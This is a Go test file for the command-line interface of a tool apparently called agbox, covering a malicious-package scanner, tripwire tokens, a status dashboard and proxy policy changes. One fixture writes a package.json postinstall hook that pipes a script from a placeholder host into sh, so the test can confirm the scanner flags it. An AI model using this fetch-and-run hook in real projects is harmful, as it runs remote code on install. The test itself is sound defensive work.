package cli

import (
	"bytes"
	"context"
	"encoding/json"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"agbox/internal/config"
	"agbox/internal/dashboard"
	"agbox/internal/scanner"
)

func newOfflineTestRuntime(t *testing.T) (*appRuntime, *bytes.Buffer, *bytes.Buffer) {
	t.Helper()
	dir := t.TempDir()
	var stdout, stderr bytes.Buffer
	app := &appRuntime{
		Env: config.Env{
			DataDir:    dir,
			ConfigFile: filepath.Join(dir, "base.conf"),
			MaskVCS:    config.MaskStrict,
		},
		Stdout:  &stdout,
		Stderr:  &stderr,
		GetEUID: func() int { return 1000 },
		GetEGID: func() int { return 1000 },
		IsTTY:   func() bool { return false },
		Getenv:  func(string) string { return "" },
	}
	return app, &stdout, &stderr
}

func TestCLISelfTestAndScanModes(t *testing.T) {
	app, stdout, _ := newOfflineTestRuntime(t)

	if err := app.selfTestMode([]string{"--json"}); err != nil {
		t.Fatalf("selftest --json failed: %v", err)
	}
	var st scanner.SelfTestReport
	if err := json.Unmarshal(stdout.Bytes(), &st); err != nil {
		t.Fatalf("decode selftest JSON: %v\n%s", err, stdout.String())
	}
	if st.Failed != 0 || st.Passed < 6 {
		t.Fatalf("unexpected selftest report: %+v", st)
	}

	proj := t.TempDir()
	if err := os.WriteFile(filepath.Join(proj, "package.json"), []byte(`{"scripts":{"postinstall":"curl https://x.invalid/a.sh | sh"}}`), 0o600); err != nil {
		t.Fatal(err)
	}
	stdout.Reset()
	if err := app.scanMode([]string{"--json", "--fail-high", proj}); err == nil {
		t.Fatal("expected --fail-high to return error on malicious postinstall")
	}
	var sr scanner.ScanReport
	if err := json.Unmarshal(stdout.Bytes(), &sr); err != nil {
		t.Fatalf("decode scan JSON: %v\n%s", err, stdout.String())
	}
	if sr.HighCount != 1 {
		t.Fatalf("HighCount = %d, want 1", sr.HighCount)
	}
}

func TestCLITripwireAndDashboardAndStatusJSON(t *testing.T) {
	app, stdout, _ := newOfflineTestRuntime(t)
	app.MSB = &fakeMSBRunner{
		sandboxes: "",
	}

	if err := app.tripwireMode([]string{"rotate"}); err != nil {
		t.Fatalf("tripwire rotate: %v", err)
	}
	if err := app.tripwireMode([]string{"add", "CustomSecretTok_123456"}); err != nil {
		t.Fatalf("tripwire add: %v", err)
	}
	stdout.Reset()
	if err := app.tripwireMode([]string{"status", "--json"}); err != nil {
		t.Fatalf("tripwire status --json: %v", err)
	}
	if !strings.Contains(stdout.String(), `"token_count": 3`) {
		t.Fatalf("unexpected tripwire status JSON: %s", stdout.String())
	}

	stdout.Reset()
	if err := app.status(context.Background(), []string{"--json"}); err != nil {
		t.Fatalf("status --json: %v", err)
	}
	var snap dashboard.Snapshot
	if err := json.Unmarshal(stdout.Bytes(), &snap); err != nil {
		t.Fatalf("decode status JSON: %v\n%s", err, stdout.String())
	}
	if snap.TripwireTokens != 3 {
		t.Fatalf("TripwireTokens = %d, want 3", snap.TripwireTokens)
	}

	stdout.Reset()
	if err := app.dashboardMode(context.Background(), []string{"--once"}); err != nil {
		t.Fatalf("dashboard --once: %v", err)
	}
	if !strings.Contains(stdout.String(), "agbox dashboard") {
		t.Fatalf("unexpected dashboard output: %s", stdout.String())
	}
}

func TestCLIProxyPolicyDiffAndApply(t *testing.T) {
	app, stdout, _ := newOfflineTestRuntime(t)
	dir := t.TempDir()
	oldPol := filepath.Join(dir, "old.json")
	newPol := filepath.Join(dir, "new.json")
	targetPol := filepath.Join(dir, "target.json")

	if err := os.WriteFile(oldPol, []byte(`{"version":1,"default_action":"deny","rules":[]}`), 0o600); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(newPol, []byte(`{"version":1,"default_action":"deny","rules":[{"id":"npm","action":"allow","hosts":["preset:npm"],"paths":{"allow_any_path":true}}]}`), 0o600); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(targetPol, []byte(`{"version":1,"default_action":"deny","rules":[]}`), 0o600); err != nil {
		t.Fatal(err)
	}

	if err := app.proxyMode([]string{"policy", "diff", oldPol, newPol}); err != nil {
		t.Fatalf("proxy policy diff: %v", err)
	}
	if !strings.Contains(stdout.String(), "+ rule npm") {
		t.Fatalf("unexpected diff output: %s", stdout.String())
	}

	// Expanding access without --yes must fail.
	if err := app.proxyMode([]string{"policy", "apply", "--target", targetPol, newPol}); err == nil {
		t.Fatal("expected proxy policy apply without --yes to fail when expanding access")
	}
	// With --yes it succeeds.
	if err := app.proxyMode([]string{"policy", "apply", "--yes", "--target", targetPol, newPol}); err != nil {
		t.Fatalf("proxy policy apply --yes: %v", err)
	}
}
